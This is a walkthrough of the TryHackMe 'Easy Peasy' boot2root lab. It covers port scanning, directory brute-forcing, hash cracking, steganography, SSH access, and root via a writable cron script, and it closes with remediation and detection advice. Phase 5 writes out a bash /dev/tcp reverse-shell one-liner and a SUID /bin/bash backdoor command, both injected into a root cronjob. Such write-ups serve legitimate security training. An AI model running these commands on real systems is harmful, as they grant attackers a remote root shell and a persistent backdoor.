# TryHackMe: Easy Peasy — Full Lab Writeup

| Field | Details |
|---|---|
| **Platform** | [TryHackMe — Easy Peasy](https://tryhackme.com/room/easypeasyctf) |
| **Category** | Boot2Root / Web Enumeration / Linux Privilege Escalation |
| **Difficulty** | Easy |
| **Date** | 2026-12-28 |
| **Tools Used** | Nmap, GoBuster, CyberChef, John the Ripper, Steghide, SSH, Netcat |

## Overview

**Easy Peasy** is an introductory Linux boot2root Capture The Flag (CTF) machine designed to practice the core penetration testing kill chain: full-port enumeration, nested web directory discovery, hash identification and cracking, steganography, and Linux privilege escalation via a misconfigured cronjob.

*(Note: Actual flag values are redacted in this writeup in accordance with responsible CTF publishing practices.)*

### Attack Chain Summary

| Stage | Target / Vector | Technique & Tools | Outcome |
|---|---|---|---|
| **1. Recon** | Target IP (`-p-`) | Full TCP port & service scan (`nmap`) | Ports `80` (Nginx), `6498` (SSH), `65524` (Apache) |
| **2. Web Enum (Port 80)** | `/hidden/whatever` | Recursive directory brute-forcing (`gobuster`), Base64 decoding | **Flag 1** |
| **3. Web Enum (Port 65524)** | `robots.txt` & HTML source | MD5 lookup, source inspection, Base62 decoding | **Flag 2**, **Flag 3**, hidden path `/n0th1ng3ls3m4tt3r` |
| **4. Crypto & Stego** | `/n0th1ng3ls3m4tt3r` | GOST hash cracking (`john`), steganography (`steghide`), Binary-to-ASCII | SSH credentials for user `boring` |
| **5. Initial Access** | Port `6498` (SSH) | SSH login, ROT13 decoding | Shell as `boring` + **User Flag** |
| **6. PrivEsc** | `/etc/crontab` | Hijacking a writable root script (`.mysecretcronjob.sh`) | `root` shell + **Root Flag** |

---

## Phase 1: Network & Service Enumeration (Nmap)

A default `nmap` scan only checks the 1,000 most common TCP ports, which on this machine only catches port `80`. Running a full scan across all 65,535 ports exposes the complete attack surface:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

* **`-p-`:** Scans every TCP port (`1`–`65535`), catching services intentionally moved to non-standard high ports.
* **`-sV`:** Probes open ports to identify exact service versions.
* **`-sC`:** Runs default Nmap NSE scripts (checking `robots.txt`, HTTP titles, SSH host keys, etc.).

### Discovered Services
* **Port `80` (HTTP):** Nginx `1.16.1` serving the default Nginx welcome page.
* **Port `6498` (SSH):** OpenSSH running on a non-standard port ("security through obscurity").
* **Port `65524` (HTTP):** Apache HTTP Server hosting a separate web application.

---

## Phase 2: Web Enumeration & Encoding Layers

### 1. Port `80` (Nginx) — Nested Directories & Base64
Because the landing page is a default Nginx page, directory brute-forcing is used to uncover hidden paths:

```bash
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
```

* **First hit:** `/hidden`, which displays a "dead end" image—a deliberate decoy to make beginners stop early.
* **Second pass:** Running GoBuster *inside* `/hidden` uncovers `/hidden/whatever`.
* **Source inspection:** The rendered page looks empty, but viewing the HTML source (`Ctrl+U` or `curl`) reveals a Base64-encoded string (`ZmxhZ3tmMXJzN19mbDRnfQ==`).
* **Decoding:**
  ```bash
  echo 'ZmxhZ3tmMXJzN19mbDRnfQ==' | base64 -d
  ```
  This reveals **Flag 1** (`flag{REDACTED}`).

### 2. Port `65524` (Apache) — `robots.txt`, MD5, and Base62
Enumerating the second web server at `http://<TARGET_IP>:65524/` reveals three clues:

1. **`robots.txt` (Flag 2):** Checking `/robots.txt` shows an unusual 32-character hexadecimal string placed in the `User-Agent` field. Its length and character set identify it as an **MD5** hash, which resolves via an MD5 lookup/cracker to **Flag 2** (`flag{REDACTED}`).
2. **Apache Default Page Source (Flag 3):** Reading through the HTML source of the Apache default page reveals **Flag 3** (`flag{REDACTED}`) embedded directly in the text.
3. **Hidden Path (Base62):** Hidden inside the HTML source is a comment hinting at a "base" encoding next to the string `ObsJmP173N2X6dOrAgEAL0Vu`. Unlike Base64, it has no `=` padding and uses only alphanumeric characters (`0-9`, `A-Z`, `a-z`)—identifying it as **Base62**. Decoding it in CyberChef reveals the hidden directory: `/n0th1ng3ls3m4tt3r`.

---

## Phase 3: Hash Cracking & Steganography

Visiting `http://<TARGET_IP>:65524/n0th1ng3ls3m4tt3r` displays a Matrix-style image (`binarycodepixabay.jpg`) and hides a 64-character hex hash inside the page's HTML source.

### 1. Cracking the GOST Hash
Although 64 hex characters often look like SHA-256, this specific hash uses the **GOST** hashing algorithm. Using John the Ripper with the room's downloadable `easypeasy.txt` wordlist cracks it immediately:

```bash
john --format=gost --wordlist=easypeasy.txt hash.txt
```

* **Recovered Passphrase:** `mypasswordforthatjob`

### 2. Extracting Hidden Data with Steghide
**Steganography** hides files inside benign media like JPEGs without visibly changing the image. Download `binarycodepixabay.jpg` and extract its hidden payload using the cracked passphrase:

```bash
steghide extract -sf binarycodepixabay.jpg
```

This outputs `secrettext.txt`, which contains the username **`boring`** and a password written in raw **binary** (`0`s and `1`s).

### 3. Decoding Binary to ASCII
Feeding the binary string into CyberChef's **From Binary** operation converts it into the cleartext SSH password: `iconvertedmypasswordtobinary`.

---

## Phase 4: Initial Access & User Flag

Using the discovered credentials on the non-standard SSH port found during Nmap scanning:

```bash
ssh -p 6498 boring@<TARGET_IP>
```

Inside `boring`'s home directory, reading `user.txt` yields a scrambled flag accompanied by a hint that it looks "rotated". Applying a **ROT13** Caesar cipher (shifting every letter by 13 places in the alphabet) reveals the readable **User Flag** (`flag{REDACTED}`).

---

## Phase 5: Privilege Escalation (Writable Root Cronjob)

Because `boring` does not have `sudo` privileges (`sudo -l` fails), standard Linux local enumeration moves to scheduled tasks by reading `/etc/crontab`:

```bash
cat /etc/crontab
```

### The Vulnerability
A cronjob is scheduled to run **every minute** (`* * * * *`) as **`root`**, executing `/var/www/.mysecretcronjob.sh`. Checking its permissions with `ls -la /var/www/.mysecretcronjob.sh` shows it is **world-writable**—meaning `boring` can edit a script that `root` blindly executes every 60 seconds.

### Exploitation Options

* **Option A — Reverse Shell (Network-based):**
  Start a Netcat listener on the attack machine (`nc -lvnp 4444`), then append a Bash reverse shell to the cron script:
  ```bash
  echo 'bash -i >& /dev/tcp/<YOUR_VPN_IP>/4444 0>&1' >> /var/www/.mysecretcronjob.sh
  ```
  Within one minute, `root` runs the script and returns an interactive root shell.

* **Option B — SUID Bash (Local-only, no listener needed):**
  Append a command that sets the **SUID bit** on `/bin/bash`:
  ```bash
  echo 'chmod +s /bin/bash' >> /var/www/.mysecretcronjob.sh
  ```
  Wait one minute, verify the `s` permission (`ls -la /bin/bash`), and run `/bin/bash -p` (the `-p` flag preserves the elevated effective UID) to spawn a root shell locally.

Once `root`, listing `/root` with `ls -la` reveals the hidden `.root.txt` file containing the final **Root Flag** (`flag{REDACTED}`).

---

## Remediation, Detection & Real-World Takeaways

Even though steganography and cipher puzzles are CTF-style mechanics, three core failures in Easy Peasy mirror real production breaches:

1. **Obscurity Is Not Security:** Moving SSH to port `6498` or hiding endpoints at unlinked URLs does not stop automated full-port scanners (`-p-`) or directory brute-forcers.
2. **Encoding Is Not Encryption:** Base64, Base62, Binary, and ROT13 provide zero confidentiality—anyone who finds the string can reverse it instantly without a secret key.
3. **Broken File Permissions on Privileged Jobs:** A single misconfigured permission on a root-owned cron script, systemd service, or backup job turns any low-privileged foothold into full host compromise.

### Defensive Controls
* **Remediation:** Lock down permissions (`chown root:root` and `chmod 700`) on all scripts executed by `root` cronjobs; remove sensitive comments, unused paths, and embedded credentials from web roots; enforce SSH key-based authentication.
* **Detection:** Monitor file integrity (e.g., `auditd` or AIDE) on scripts referenced in `/etc/crontab`, alert on unexpected outbound reverse-shell connections from privileged accounts, and flag rapid directory-scanning bursts in Nginx/Apache access logs.
